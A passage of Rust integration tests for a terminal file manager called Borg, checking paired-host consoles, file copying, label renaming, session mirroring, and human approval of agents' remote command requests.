    ensure!(result["isError"] == false, "{text}");
    ensure!(text.starts_with("1 of 1 paired hosts: 1 answering."), "{text}");
    ensure!(text.contains(&format!("{name} (remote:{name}): answering in ")), "{text}");
    let report = &result["structuredContent"]["hosts"][0];
    ensure!(report["target"] == format!("remote:{name}") && report["reach"] == "answering", "{report}");
    ensure!(report["figures"]["cores"].as_u64().is_some_and(|cores| cores > 0), "{report}");
    ensure!(report["borg"].is_string() && report["older_borg"] == false, "{report}");

    let (error, text) = mcp.call("hosts", serde_json::json!({ "filter": "no-such-host" }))?;
    ensure!(!error && text == "0 of 1 paired hosts.", "{text}");
    ensure!(fs::read_to_string(computer.join("hosts-seen.json"))?.contains("\": "), "the answer is remembered");
    Ok(())
}

#[test]
fn remote_panel_console_preserves_its_shell_while_idle_and_parked() -> Result<()> {
    let relay = relay_with_idle_proxy(std::time::Duration::from_secs(25))?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("idle-console-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(150, 34).label("idle-console-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send(keys::enter())?;
    local.wait_text(&format!("Host {name}:Default"))?;
    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default console"))?;
    local.send("keep_console=alive")?.send(keys::enter())?;
    local.wait_until("remote shell ready before waiting", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    local.send("printf '%s' \"$keep_console\"")?;
    let until = std::time::Instant::now() + std::time::Duration::from_secs(35);
    while std::time::Instant::now() < until {
        local.pump(std::time::Duration::from_millis(100))?;
        ensure!(local.snapshot().contains(&format!("Host {name}:Default console")), "the idle console stays open");
    }
    local.send(keys::enter())?;
    local.wait_until("remote prompt after the kept value", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "alive$")
    })?;
    local.send(keys::ctrl('o'))?;
    let panels = local.wait_text("F1Help")?;
    let borders = |s: &Snapshot| (s.style_at(0, 0).fg, s.style_at(s.cols() / 2, 0).fg);
    let (active, inactive) = borders(&panels);
    local.send(keys::tab())?;
    local.wait_until("the local panel active", |s| borders(s) == (inactive, active))?;
    let until = std::time::Instant::now() + std::time::Duration::from_secs(35);
    while std::time::Instant::now() < until {
        local.pump(std::time::Duration::from_millis(100))?;
        ensure!(!local.snapshot().contains("Remote console is closed"), "the parked console stays open");
    }
    local.send(keys::tab())?.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default console"))?;
    local.send("printf '%s' \"$keep_console\" > \"$HOME/idle-console-proof\"")?.send(keys::enter())?;
    local.wait_until("the same remote shell survived idle and parked time", |_| {
        fs::read(host.home().join("idle-console-proof")).is_ok_and(|data| data == b"alive")
    })?;
    ensure!(!client.home().join("idle-console-proof").exists());
    Ok(())
}

#[test]
fn remote_panel_console_follows_the_right_panel_and_ctrl_o_stays_remote() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let grabber = host.home().join("remote-grabber.sh");
    fs::write(
        &grabber,
        r#"mode="$1"
stty raw -echo -iexten min 0 time 1
if [ "$mode" = alternate ]; then printf '\033[?1049h'; fi
draw() { printf '\033[H\033[2Jremote-fullscreen-%s\033[2;1Hremote-size=%s' "$mode" "$(stty size)"; }
trap draw WINCH
draw
while :; do
    key=$(dd bs=1 count=1 2>/dev/null)
    [ -z "$key" ] && continue
    code=$(printf '%s' "$key" | od -An -tu1 | tr -d ' ')
    [ "$code" = 15 ] && break
    printf '\033[4;1Hremote-key=%s' "$code"
done
trap - WINCH
stty sane
if [ "$mode" = alternate ]; then printf '\033[?1049l'; fi
printf '\r\nremote-got=%s\r\n' "$code"
"#,
    )?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("console-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(150, 34).label("console-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::tab())?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send(keys::enter())?;
    local.wait_text(&format!("Host {name}:Default"))?;
    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default console"))?;
    local.send("printf 'remote-proof' > \"$HOME/remote-console-proof\"")?;
    local.send(keys::enter())?;
    local.wait_until("command executed on the host", |_| {
        holds(&host.home().join("remote-console-proof"), "remote-proof")
    })?;
    ensure!(!client.home().join("remote-console-proof").exists());
    local.send(interruptible("\"$HOME/remote-sleeping\""))?;
    local.send(keys::enter())?;
    local.wait_until("remote command running", |_| host.home().join("remote-sleeping").exists())?;
    local.send(keys::ctrl('c'))?;
    local.send("printf 'interrupt-proof' > \"$HOME/interrupt-proof\"")?;
    local.send(keys::enter())?;
    local.wait_until("Ctrl-C interrupts the remote command", |_| host.home().join("interrupt-proof").exists())?;
    local.wait_text("printf 'interrupt-proof'")?;
    local.wait_until("remote prompt is ready to switch panels", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;

    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default"))?;
    local.send(keys::tab())?;
    local.send(keys::ctrl('o'))?;
    local.wait_text("Borg console")?;
    local.send("printf 'local-proof' > \"$HOME/local-console-proof\"")?;
    local.send(keys::enter())?;
    local.wait_until("local console restored", |_| client.home().join("local-console-proof").exists())?;
    ensure!(!host.home().join("local-console-proof").exists());
    local.wait_text("printf 'local-proof'")?;
    local.wait_until("local prompt is ready to switch panels", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    local.send(keys::ctrl('o'))?;
    local.send(keys::tab())?;
    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default console"))?;
    for (mode, cols, rows) in [("normal", 90, 27), ("alternate", 120, 32)] {
        local.send(keys::ctrl('o'))?;
        local.wait_text("F1He")?;
        local.send(format!("bash '{}' {mode}", grabber.display()))?;
        local.send(keys::enter())?;
        local.wait_text(&format!("remote-fullscreen-{mode}"))?;
        local.send(keys::f(1))?;
        local.wait_text("remote-key=80")?;
        ensure!(!local.snapshot().contains("Remote access to this borg"));
        local.resize(cols, rows)?;
        local.wait_text(&format!("remote-size={} {cols}", rows - 1))?;
        local.send(keys::ctrl('o'))?;
        local.wait_until("panels return after the remote app exits", |screen| {
            screen.contains("F1He") && !screen.contains("remote-fullscreen-")
        })?;
        local.send(keys::ctrl('o'))?;
        local.wait_text("remote-got=15")?;
    }
    local.send("cd ")?;
    local.send(format!("'{}'", host.work().join("alpha").display()))?;
    local.send(keys::enter())?;
    local.send(keys::ctrl('o'))?;
    local.wait_text("one.txt")?;
    ensure!(remote.snapshot().contains("4 items"), "the remote Borg's own panels stay in their original folder");
    Ok(())
}

#[test]
#[ignore = "requires a paired Linux host with procps top and BORG_TEST_REMOTE_* settings"]
fn paired_linux_top_captures_the_remote_console_resizes_and_restores_the_prompt() -> Result<()> {
    let state = std::path::PathBuf::from(std::env::var("BORG_TEST_REMOTE_STATE")?);
    let machine = std::env::var("BORG_TEST_REMOTE_MACHINE")?;
    let session = std::env::var("BORG_TEST_REMOTE_SESSION")?;
    let servers: serde_json::Value = serde_json::from_slice(&fs::read(state.join("link/servers.json"))?)?;
    let server = servers
        .as_array()
        .context("paired servers")?
        .iter()
        .find(|server| server["name"].as_str() == Some(machine.as_str()))
        .context("paired test machine")?;
    let client = fixture()?;
    client.configure(&format!(
        "return-to-panels = false\nrelay = {:?}\n[plugins]\nagent-cloud = false\n",
        server["relay"].as_str().context("relay")?
    ))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in ["key", "computer-key", "computer.json"] {
        if state.join("link").join(file).exists() {
            fs::copy(state.join("link").join(file), client.state().join("link").join(file))?;
        }
    }
    fs::write(client.state().join("link/servers.json"), serde_json::to_vec(&serde_json::json!([server]))?)?;
    let mut local = Session::builder(BORG, &client).size(140, 34).label("live-remote-top").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    let label = format!("Host {machine} · {session} ·");
    local.wait_text(&label)?;
    local.send(keys::key(KeyCode::Home))?;
    let mut selected = false;
    for _ in 0..64 {
        let screen = local.settle()?;
        let (x, y) = screen.find(&label).context("session in picker")?;
        let (base_x, base_y) = screen.find("This Borg:").context("picker body")?;
        if screen.style_at(x, y).bg != screen.style_at(base_x, base_y).bg {
            selected = true;
            break;
        }
        local.send(keys::down())?;
    }
    ensure!(selected, "test session could not be selected");
    local.send(keys::enter())?;
    local.wait_text(&format!("Host {machine}:{session}"))?;
    local.send("top -d 0.5")?.send(keys::enter())?;
    local.wait_text("load average")?;
    let screen = local.wait_text("program running")?;
    ensure!(!screen.contains("F1Help"));
    let images = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../target/screenshots/remote-top");
    fs::create_dir_all(&images)?;
    screen.save_png(&images.join("initial.png"))?;
    local.send("h")?;
    let help = local.wait_text("Help for Interactive Commands")?;
    help.save_png(&images.join("help.png"))?;
    local.send("q")?;
    local.wait_text("load average")?;
    local.resize(100, 26)?;
    let resized = local.wait_until("top resized with the remote console", |screen| {
        screen.cols() == 100
            && screen.rows() == 26
            && screen.contains("load average")
            && screen.lines()[25].contains("program running")
    })?;
    resized.save_png(&images.join("resized.png"))?;
    local.send("q")?;
    local.wait_text("F1Help")?;
    local.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {machine}:{session} console"))?;
    local.send("printf '__TOP_RETURN__:%s:%s\\n' \"$(stty size)\" \"$(uname -n)\"")?.send(keys::enter())?;
    local.wait_text(&format!("__TOP_RETURN__:25 100:{machine}"))?;
    local.send(keys::ctrl('o'))?;
    let restored = local.wait_text("F1Help")?;
    restored.save_png(&images.join("restored.png"))?;
    Ok(())
}

/// One call on a channel to a paired borg, and its reply.
fn link_call(
    runtime: &tokio::runtime::Runtime,
    channel: &mut borg_link::Channel,
    tool: &str,
    args: serde_json::Value,
) -> Result<serde_json::Value> {
    runtime.block_on(async {
        channel.send(&serde_json::to_vec(&serde_json::json!({ "tool": tool, "args": args }))?).await?;
        let bytes =
            tokio::time::timeout(std::time::Duration::from_secs(30), channel.recv()).await??.context("reply")?;
        Ok(serde_json::from_slice(&bytes)?)
    })
}

/// A channel to the server the computer whose borg keeps its key in `computer` paired with,
/// opened with `hello`.
fn link_channel(runtime: &tokio::runtime::Runtime, computer: &Path, hello: &str) -> Result<borg_link::Channel> {
    let servers: serde_json::Value = serde_json::from_slice(&fs::read(computer.join("link/servers.json"))?)?;
    let relay = borg_link::Relay::parse(servers[0]["relay"].as_str().unwrap()).unwrap();
    let key = borg_link::unhex(servers[0]["key"].as_str().unwrap()).unwrap();
    let identity = computer_identity(computer)?;
    runtime.block_on(async {
        let socket = borg_link::relay::dial(&relay, &key).await?;
        let mut channel =
            borg_link::initiate(socket, &identity, &key, hello.as_bytes(), borg_link::Exchange::PostQuantum).await?;
        let answer: serde_json::Value = serde_json::from_slice(&channel.recv().await?.context("hello")?)?;
        ensure!(answer["ok"] == true, "{answer}");
        Ok(channel)
    })
}

#[test]
fn an_agents_request_on_a_paired_host_is_answered_from_the_borg_whose_panel_shows_it() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("asks-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(150, 34).label("asks-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::tab())?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send(keys::enter())?;
    local.wait_text(&format!("Host {name}:Default"))?;

    let proof = host.home().join("forwarded-proof");
    let mut mcp = remote_mcp(&computer, &name)?;
    let command = format!("printf approved-here > '{}'", proof.display());
    let asking = std::thread::spawn(move || {
        let ran = mcp.call("run", serde_json::json!({ "command": command }));
        (mcp, ran)
    });
    remote.wait_text("forwarded-proof")?;
    let shown = local.wait_text(&format!("Remote on {name}"))?;
    ensure!(shown.contains("forwarded-proof") && shown.contains("[ No ]"), "{}", shown.text());
    ensure!(shown.contains(&format!("Host {name}:Default")), "the local panels stay behind the dialog");
    approve(&mut local)?;
    remote.wait_gone(AGENT_ASK)?;
    let (mut mcp, ran) = asking.join().unwrap();
    let (error, text) = ran?;
    ensure!(!error && text.starts_with("exit 0"), "{text}");
    ensure!(holds(&proof, "approved-here"), "the command ran on the server");

    let asking = std::thread::spawn(move || {
        let ran = mcp.call("run", serde_json::json!({ "command": "echo answered-there" }));
        (mcp, ran)
    });
    local.wait_text("echo answered-there")?;
    remote.wait_text("echo answered-there")?;
    decline(&mut remote)?;
    local.wait_gone(AGENT_ASK)?;
    local.wait_text(&format!("Answered on {name}"))?;
    let (mut mcp, ran) = asking.join().unwrap();
    let (error, text) = ran?;
    ensure!(error && text.contains("declined"), "{text}");

    let asking = std::thread::spawn(move || mcp.call("run", serde_json::json!({ "command": "echo still-waits" })));
    remote.wait_text("echo still-waits")?;
    local.wait_text("echo still-waits")?;
    let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build()?;
    let mut viewer = link_channel(&runtime, &computer, r#"{"kind":"viewer"}"#)?;
    let reply = link_call(&runtime, &mut viewer, "asks_wait", serde_json::json!({ "session": "default", "after": 0 }))?;
    ensure!(reply["ok"] == true, "{reply}");
    let feed: serde_json::Value = serde_json::from_str(reply["text"].as_str().unwrap())?;
    let waiting = feed["waiting"].as_array().context("waiting asks")?;
    ensure!(waiting.len() == 1 && waiting[0]["ask"]["summary"] == "echo still-waits", "{feed}");
    let answer = serde_json::json!({ "run": feed["run"], "id": waiting[0]["id"], "approved": true });
    let forged = serde_json::json!({ "session": "default", "answer": answer });
    let refused = link_call(&runtime, &mut viewer, "run", serde_json::json!({ "command": "true" }))?;
    ensure!(refused["ok"] == false, "a viewer connection makes no other call: {refused}");
    let mut session = link_channel(&runtime, &computer, r#"{"kind":"session"}"#)?;
    let refused = link_call(&runtime, &mut session, "asks_answer", forged.clone())?;
    ensure!(refused["ok"] == false && refused["text"].as_str().unwrap().contains("unknown tool"), "{refused}");
    let mut agent = remote_mcp(&computer, &name)?;
    let (error, text) = agent.call("asks_answer", forged.clone())?;
    ensure!(error && text.contains("unknown tool"), "{text}");
    for (tool, args) in [
        ("mirror_take", serde_json::json!({ "session": "default" })),
        ("mirror_input", serde_json::json!({ "session": "default", "data": "eQ==" })),
    ] {
        let (error, text) = agent.call(tool, args)?;
        ensure!(error && text.contains("unknown tool"), "an agent cannot type into a mirror: {text}");
    }
    let mut on_server = Mcp::start(&host)?;
    on_server.request("initialize", serde_json::json!({ "protocolVersion": "2025-06-18" }))?;
    let (error, text) = on_server.call("asks_answer", forged.clone())?;
    ensure!(error && text.contains("unknown tool"), "{text}");
    let stale =
        serde_json::json!({ "session": "default", "answer": { "run": "0", "id": answer["id"], "approved": true } });
    let reply = link_call(&runtime, &mut viewer, "asks_answer", stale)?;
    ensure!(reply["text"] == "\"other_run\"", "an answer for another run of borg is refused: {reply}");
    remote.pump(std::time::Duration::from_millis(600))?;
    ensure!(remote.snapshot().contains("echo still-waits"), "the request still waits on the server");
    ensure!(local.snapshot().contains("echo still-waits"), "and on the computer");
    decline(&mut local)?;
    remote.wait_gone(AGENT_ASK)?;
    let (error, text) = asking.join().unwrap()?;
    ensure!(error && text.contains("declined"), "{text}");
    Ok(())
}

#[test]
fn remote_host_and_session_labels_can_be_renamed_reset_and_reloaded() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("relay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("rename-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, machine) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("relay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let mut local = Session::builder(BORG, &client).size(140, 34).label("rename-client").spawn()?;
    local.wait_text(READY)?;
    local.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {machine} · Default"))?;
    local.send(keys::f(2))?;
    local.wait_text("Rename host label")?;
    local.send(keys::ctrl('u'))?.send("Production")?.send(keys::enter())?;
    local.wait_text("Host Production · Default")?;
    local.send(keys::with(KeyCode::F(2), crossterm::event::KeyModifiers::SHIFT))?;
    local.wait_text("Rename session label")?;
    local.send(keys::ctrl('u'))?.send("Deploy")?.send(keys::enter())?;
    local.wait_text("Host Production · Deploy")?;
    local.send("r")?;
    local.wait_text("Host Production · Deploy")?;
    local.send(keys::enter())?;
    local.wait_text("Host Production:Deploy")?;
    local.send(keys::ctrl('o'))?;
    local.wait_text("Host Production:Deploy console")?;
    drop(local);
    let mut reopened = Session::builder(BORG, &client).size(140, 34).label("renamed-reopened").spawn()?;
    reopened.wait_text(READY)?;
    reopened.send(keys::alt(KeyCode::Char('h')))?;
    reopened.wait_text("Host Production · Deploy")?;
    reopened.wait_text(&format!("Original host: {machine} · Session: Default"))?;
    reopened.send(keys::f(2))?;
    reopened.wait_text("Rename host label")?;
    reopened.send(keys::ctrl('u'))?.send(keys::enter())?;
    reopened.wait_text(&format!("Host {machine} · Deploy"))?;
    reopened.send(keys::with(KeyCode::F(2), crossterm::event::KeyModifiers::SHIFT))?;
    reopened.wait_text("Rename session label")?;
    reopened.send(keys::ctrl('u'))?.send(keys::enter())?;
    reopened.wait_text(&format!("Host {machine} · Default"))?;
    let names: serde_json::Value = serde_json::from_slice(&fs::read(client.state().join("remote-names.json"))?)?;
    ensure!(names.as_object().is_some_and(|names| names.is_empty()));
    Ok(())
}

#[test]
fn f5_copies_folders_to_a_paired_host_and_files_back_with_keep_both() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut remote = Session::builder(BORG, &host).size(130, 34).label("copy-host").spawn()?;
    remote.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut remote, &host)?;
    let client = fixture()?;
    client.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n[plugins]\nagent-cloud = false\n"))?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let contents: Vec<u8> = (0..2_100_007).map(|n| (n % 251) as u8).collect();
    fs::create_dir(client.work().join("bundle"))?;
    fs::write(client.work().join("bundle/large.dat"), &contents)?;
    fs::create_dir(client.work().join("bundle/empty"))?;
    fs::set_permissions(client.work().join("bundle/large.dat"), fs::Permissions::from_mode(0o751))?;
    std::os::unix::fs::symlink("large.dat", client.work().join("bundle/link"))?;
    let mut local = Session::builder(BORG, &client).size(150, 34).label("copy-client").spawn()?;
    local.wait_text("5 items")?;
    local.send(keys::tab())?.send(keys::alt(KeyCode::Char('h')))?;
    local.wait_text(&format!("Host {name} · Default"))?;
    local.send(keys::enter())?;
    local.wait_text(&format!("Host {name}:Default"))?;
    local.send(keys::tab())?;
    local.send(keys::ctrl('s'))?.send("bundle")?.send(keys::enter())?;
    local.send(keys::f(5))?;
    local.wait_text(&format!("Copy \"bundle\" to (host {}", name.chars().take(12).collect::<String>()))?;
    local.send(keys::ctrl('u'))?.send(host.work().to_string_lossy().as_bytes())?.send(keys::enter())?;
    local.wait_text("Copied 2 files")?;
    let uploaded = host.work().join("bundle");
    ensure!(fs::read(uploaded.join("large.dat"))? == contents);
    ensure!(uploaded.join("empty").is_dir());
    ensure!(fs::read_link(uploaded.join("link"))? == Path::new("large.dat"));
    ensure!(fs::metadata(uploaded.join("large.dat"))?.permissions().mode() & 0o777 == 0o751);

    local.send(keys::tab())?.send(keys::ctrl('o'))?;
    local.wait_text(&format!("Host {name}:Default console"))?;
    local.send(format!("cd '{}'; printf '__COPY_READY__\\n'", uploaded.display()))?.send(keys::enter())?;
    local.wait_text("__COPY_READY__")?;
    local.wait_until("remote shell prompt after cd", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    local.send(keys::ctrl('o'))?;
    local.wait_until("remote panel changed directory", |screen| {
        screen.contains("F1He")
            && screen
                .lines()
                .iter()
                .any(|line| line.chars().skip(usize::from(screen.cols() / 2)).collect::<String>().contains("large.dat"))
    })?;
    local.send(keys::ctrl('s'))?.send("large.dat")?.send(keys::enter())?;
    local.send(keys::f(5))?;
    local.wait_text("client filesystem")?;
    local.send(keys::enter())?;
    local.wait_text("Copied 1 file")?;
    ensure!(fs::read(client.work().join("large.dat"))? == contents);
    local.send(keys::f(5))?;
    local.wait_text("client filesystem")?;
    local.send(keys::enter())?;
    local.wait_text("Keep both")?;
    local.send("k")?;
    local.wait_until("download kept both files", |_| client.work().join("large (2).dat").exists())?;
    ensure!(fs::read(client.work().join("large (2).dat"))? == contents);
    use base64::Engine;
    use std::os::unix::ffi::OsStrExt;
    let interrupted = host.work().join("interrupted.bin");
    let encoded = base64::engine::general_purpose::STANDARD.encode(interrupted.as_os_str().as_bytes());
    let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build()?;
    let mut transfer = link_channel(&runtime, &computer, r#"{"kind":"session"}"#)?;
    let reply = link_call(
        &runtime,
        &mut transfer,
        "file_transfer",
        serde_json::json!({"session":"default","op":"begin","path":encoded,"size":1000,"overwrite":false}),
    )?;
    ensure!(reply["ok"] == true, "{reply}");
    let reply = link_call(
        &runtime,
        &mut transfer,
        "file_transfer",
        serde_json::json!({"session":"missing","op":"write","data":"eA=="}),
    )?;
    ensure!(reply["ok"] == false, "invalid sessions cannot continue an upload");
    let reply = link_call(
        &runtime,
        &mut transfer,
        "file_transfer",
        serde_json::json!({"session":"default","op":"write","data":"eA=="}),
    )?;
    ensure!(reply["ok"] == true, "{reply}");
    ensure!(
        fs::read_dir(host.work())?
            .any(|entry| entry.is_ok_and(|entry| entry.file_name().to_string_lossy().starts_with(".borg-copy-")))
    );
    runtime.block_on(async { drop(transfer) });
    local.wait_until("disconnect removes the incomplete host file", |_| {
        fs::read_dir(host.work()).is_ok_and(|mut entries| {
            !entries
                .any(|entry| entry.is_ok_and(|entry| entry.file_name().to_string_lossy().starts_with(".borg-copy-")))
        })
    })?;
    ensure!(!interrupted.exists());
    ensure!(remote.snapshot().contains("4 items"), "host UI remains independent of local file copies");
    Ok(())
}

#[test]
fn a_regular_named_borg_can_be_mirrored_and_controlled_without_a_background_service() -> Result<()> {
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut broker = Session::builder(BORG, &host).size(110, 30).label("native-mirror-broker").spawn()?;
    broker.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut broker, &host)?;
    let made = std::process::Command::new(BORG)
        .args(["sessions", "create", "Second"])
        .env("BORG_STATE_DIR", host.state())
        .output()?;
    ensure!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
    let mut second = Session::builder(BORG, &host)
        .args(&["--session", "Second"])
        .size(100, 28)
        .label("native-mirror-second")
        .spawn()?;
    second.wait_text(READY)?;
    let client = fixture()?;
    fs::create_dir_all(client.state().join("link"))?;
    for file in COMPUTER_FILES {
        fs::copy(computer.join("link").join(file), client.state().join("link").join(file))?;
    }
    let target = format!("{name}:Second");
    let mut mirror = Session::builder(BORG, &client)
        .args(&["mirror", &target])
        .size(140, 34)
        .label("native-mirror-client")
        .spawn()?;
    mirror.wait_text("REMOTE MIRROR - CONTROL")?;
    mirror.wait_text("hold Control and press G")?;
    mirror.wait_text("notes.txt")?;
    mirror.send(keys::f(1))?;
    mirror.wait_text("Remote access to this borg")?;
    second.wait_text("Remote access to this borg")?;
    ensure!(!broker.snapshot().contains("Remote access to this borg"), "the selected session receives the keys");
    mirror.send(keys::esc())?;
    mirror.wait_gone("Remote access to this borg")?;
    let shown = mirror.wait_text("notes.txt")?;
    let (x, y) = shown.find("notes.txt").context("notes on mirrored screen")?;
    mirror.send(mouse(0, x, y))?;
    second.wait_until("mouse selected the remote file", |screen| highlighted(screen, "notes.txt"))?;
    let command = "printf 'native-proof' > \"$HOME/native-mirror-proof\"";
    mirror.send(format!("\x1b[200~{command}\x1b[201~"))?.send(keys::enter())?;
    mirror.wait_until("pasted command ran in the selected remote Borg", |_| {
        holds(&host.home().join("native-mirror-proof"), "native-proof")
    })?;
    ensure!(!client.home().join("native-mirror-proof").exists());
    second.wait_until("remote shell returns to its prompt", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    mirror.wait_text("Borg console")?;
    mirror.send(keys::ctrl('o'))?;
    second.wait_until("remote panels before local takeover", panels_ready)?;
    mirror.wait_until("mirrored panels before local takeover", |screen| {
        screen.contains("notes.txt") && !screen.contains("Borg console")
    })?;
    let grabber = host.home().join("native-grabber.sh");
    fs::write(
        &grabber,
        r#"stty raw -echo -iexten
printf '\033[?1049h\033[2J\033[Hnative-fullscreen-ready'
key=$(dd bs=1 count=1 2>/dev/null)
code=$(printf '%s' "$key" | od -An -tu1 | tr -d ' ')
stty sane
printf '\033[?1049l\r\nnative-key=%s\r\n' "$code"
"#,
    )?;
    mirror.send(format!("bash '{}'", grabber.display()))?.send(keys::enter())?;
    mirror.wait_text("native-fullscreen-ready")?;
    second.wait_text("native-fullscreen-ready")?;
    mirror.send("q")?;
    second.wait_until("remote panels after app exits", panels_ready)?;
    mirror.wait_until("mirrored panels after app exits", |screen| {
        screen.contains("notes.txt") && !screen.contains("Borg console")
    })?;
    mirror.send(keys::ctrl('o'))?;
    mirror.wait_text("native-key=113")?;
    second.wait_until("remote prompt after full-screen app", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    mirror.send(keys::ctrl('o'))?;
    second.wait_until("remote panels after full-screen app", panels_ready)?;
    mirror.wait_until("mirrored panels after full-screen app", |screen| {
        screen.contains("notes.txt") && !screen.contains("Borg console")
    })?;
    second.send(keys::f(1))?;
    mirror.wait_text("VIEW ONLY")?;
    mirror.wait_text("Remote access to this borg")?;
    mirror.send(keys::esc())?;
    mirror.wait_until("view-only key did not close the host help", |screen| {
        screen.contains("Remote access to this borg") && screen.contains("VIEW ONLY")
    })?;
    mirror.send(keys::ctrl('t'))?;
    mirror.wait_text("REMOTE MIRROR - CONTROL")?;
    mirror.send(keys::esc())?;
    mirror.wait_gone("Remote access to this borg")?;
    mirror.send("exit")?.send(keys::enter())?;
    mirror.wait_text("No keeps the current shell running.")?;
    second.wait_text("No keeps the current shell running.")?;
    mirror.send(keys::enter())?;
    mirror.wait_gone("No keeps the current shell running.")?;
    second.wait_until("remote prompt after declining exit", |screen| {
        screen.cursor().is_some_and(|(_, row)| screen.lines()[usize::from(row)].trim() == "$")
    })?;
    mirror.send(keys::ctrl('o'))?;
    second.wait_until("remote panels after declining exit", panels_ready)?;
    second.resize(90, 26)?;
    second.wait_until("host resized", |screen| {
        screen.cols() == 90 && screen.rows() == 26 && screen.contains("notes.txt")
    })?;
    mirror.resize(70, 20)?;
    mirror.wait_text("EXIT MIRROR")?;
    mirror.resize(140, 34)?;
    mirror.wait_text("notes.txt")?;
    mirror.send(keys::ctrl('g'))?;
    ensure!(mirror.wait_exit()?.success());
    second.send(keys::f(1))?;
    second.wait_text("Remote access to this borg")?;
    Ok(())
}

#[test]
fn mirror_client_still_controls_background_host_sessions_using_pty_input() -> Result<()> {
    use base64::Engine;
    let relay = relay()?;
    let host = fixture()?;
    host.configure(&format!("return-to-panels = false\nrelay = \"{relay}\"\n"))?;
    let mut regular = Session::builder(BORG, &host).size(130, 34).label("service-mirror-pairing").spawn()?;
    regular.wait_text(READY)?;
    let (computer, name) = pair_computer(&mut regular, &host)?;
    regular.send(keys::f(10))?.send("y")?;
    regular.wait_exit()?;
    drop(regular);
    let mut service =
        Session::builder(BORG, &host).args(&["service", "run"]).size(130, 34).label("service-mirror-host").spawn()?;
    let runtime = tokio::runtime::Builder::new_multi_thread().enable_all().build()?;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(30);
    let mut probe = loop {
        match link_channel(&runtime, &computer, r#"{"kind":"session"}"#) {
            Ok(channel) => break channel,
